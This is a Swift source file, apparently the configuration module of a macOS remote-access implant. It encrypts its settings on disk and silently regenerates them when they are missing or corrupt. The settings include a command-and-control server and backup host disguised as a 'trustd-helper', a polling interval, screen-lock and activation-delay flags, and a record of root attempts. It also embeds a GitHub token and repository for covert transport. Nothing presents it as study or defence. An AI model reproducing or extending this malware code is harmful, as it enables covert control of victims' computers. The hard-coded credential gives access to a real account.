import Foundation
import CryptoKit

/// Бинарный зашифрованный конфиг: magic-заголовок, тело под AES-GCM.
/// Битый или отсутствующий файл молча пересоздаётся с дефолтами.
struct Config {
    var deviceID: String
    var c2URL: String
    var pollInterval: Double
    var keys: [String: String]
    var ghub: [String: String]
    var lockFlag: Bool
    var lockMinutes: Int
    var firstDelay: Int
    var activated: Bool
    var rootTried: Bool

    private static let magic = Data("VZC1".utf8)
    private static let version: UInt16 = 6

    // MARK: - persistence

    static func load() -> Config {
        var config: Config
        if let blob = try? Data(contentsOf: Env.configFile),
           let plain = Crypto.open(blob),
           let decoded = decode(plain) {
            config = decoded
        } else {
            config = defaults()
            config.save()
            Log.info("config provisioned device=\(config.deviceID) file=\(Env.configFile.path)")
        }
        if let override = env("SYSCOPE_C2_URL") { config.c2URL = override }
        if let backup = env("SYSCOPE_C2_BACKUP") { config.keys["c2_backup"] = backup }
        if let token = env("SYSCOPE_GH_TOKEN") { config.ghub["token"] = token }
        if let branch = env("SYSCOPE_GH_BRANCH") { config.ghub["branch"] = branch }
        if let dir = env("SYSCOPE_GH_DIR") { config.ghub["dir"] = dir }
        if let repo = env("SYSCOPE_GH_REPO") {
            let parts = repo.split(separator: "/")
            if parts.count == 2 { config.ghub["owner"] = String(parts[0]); config.ghub["repo"] = String(parts[1]) }
        }
        return config
    }

    private static func env(_ name: String) -> String? {
        let value = ProcessInfo.processInfo.environment[name]
        return (value?.isEmpty ?? true) ? nil : value
    }

    func save() {
        Env.ensureStateDir()
        guard let plain = Config.encode(self), let blob = Crypto.seal(plain) else {
            Log.error("config seal failed")
            return
        }
        try? blob.write(to: Env.configFile, options: .atomic)
        try? FileManager.default.setAttributes(
            [.posixPermissions: 0o600], ofItemAtPath: Env.configFile.path)
    }

    private static func defaults() -> Config {
        let publicKey = Crypto.publicKey.rawRepresentation
        let hex = publicKey.map { String(format: "%02x", $0) }.joined()
        return Config(
            deviceID: (Env.isRoot ? "s-" : "u-") + String(hex.prefix(30)),
            c2URL: "https://c2.trustd-helper.dev",
            pollInterval: 15,
            keys: ["pub": hex, "c2_backup": "https://edge.trustd-helper.dev"],
            ghub: [
                "owner": "invinby",
                "repo": Transport.defaultRepo,
                "branch": "main",
                "dir": "dev",
                "token": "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",
            ],
            lockFlag: false,
            lockMinutes: 5,
            firstDelay: 10,
            activated: false,
            rootTried: false
        )
    }

    // MARK: - binary codec

    private static func encode(_ config: Config) -> Data? {
        var writer = Writer()
        writer.raw(magic)
        writer.u16(version)
        writer.string(config.deviceID)
        writer.string(config.c2URL)
        writer.f64(config.pollInterval)
        writer.map(config.keys)
        writer.map(config.ghub)
        writer.u16(UInt16(max(0, config.lockMinutes)))
        writer.u16(config.lockFlag ? 1 : 0)
        writer.u16(UInt16(max(0, config.firstDelay)))
        writer.u16((config.activated ? 1 : 0) | (config.rootTried ? 2 : 0))
        return writer.data
    }

    private static func decode(_ data: Data) -> Config? {
        var reader = Reader(data)
        guard reader.raw(count: 4) == magic, reader.u16() == version,
              let deviceID = reader.string(),
              let c2URL = reader.string(),
              let pollInterval = reader.f64(),
              let keys = reader.map(),
              let ghub = reader.map(),
              let lockMinutes = reader.u16(), let lockFlag = reader.u16(),
              let firstDelay = reader.u16(), let stateFlags = reader.u16() else { return nil }
        return Config(deviceID: deviceID, c2URL: c2URL,
                      pollInterval: max(1, pollInterval), keys: keys, ghub: ghub,
                      lockFlag: lockFlag == 1, lockMinutes: Int(lockMinutes),
                      firstDelay: Int(firstDelay), activated: stateFlags & 1 == 1, rootTried: stateFlags & 2 == 2)
    }
}

private struct Writer {
    var data = Data()
    mutating func raw(_ bytes: Data) { data.append(bytes) }
    mutating func u16(_ value: UInt16) { withUnsafeBytes(of: value.bigEndian) { data.append(contentsOf: $0) } }
    mutating func f64(_ value: Double) { withUnsafeBytes(of: value.bitPattern.bigEndian) { data.append(contentsOf: $0) } }
    mutating func string(_ value: String) {
        let bytes = Data(value.utf8)
        u16(UInt16(bytes.count))
        data.append(bytes)
    }
    mutating func map(_ value: [String: String]) {
        let items = value.sorted { $0.key < $1.key }
        u16(UInt16(items.count))
        for (name, item) in items { string(name); string(item) }
    }
}

private struct Reader {
    private let data: Data
    private var offset = 0
    init(_ data: Data) { self.data = data }

    mutating func raw(count: Int) -> Data? {
        guard offset + count <= data.count else { return nil }
        let slice = data.subdata(in: offset..<(offset + count))
        offset += count
        return slice
    }
    mutating func u16() -> UInt16? {
        guard let bytes = raw(count: 2) else { return nil }
        return bytes.withUnsafeBytes { $0.load(as: UInt16.self).bigEndian }
    }
    mutating func f64() -> Double? {
        guard let bytes = raw(count: 8) else { return nil }
        let bits = bytes.withUnsafeBytes { $0.load(as: UInt64.self).bigEndian }
        return Double(bitPattern: bits)
    }
    mutating func string() -> String? {
        guard let length = u16(), let bytes = raw(count: Int(length)) else { return nil }
        return String(data: bytes, encoding: .utf8)
    }
    mutating func map() -> [String: String]? {
        guard let count = u16() else { return nil }
        var result: [String: String] = [:]
        for _ in 0..<count {
            guard let name = string(), let value = string() else { return nil }
            result[name] = value
        }
        return result
    }
}
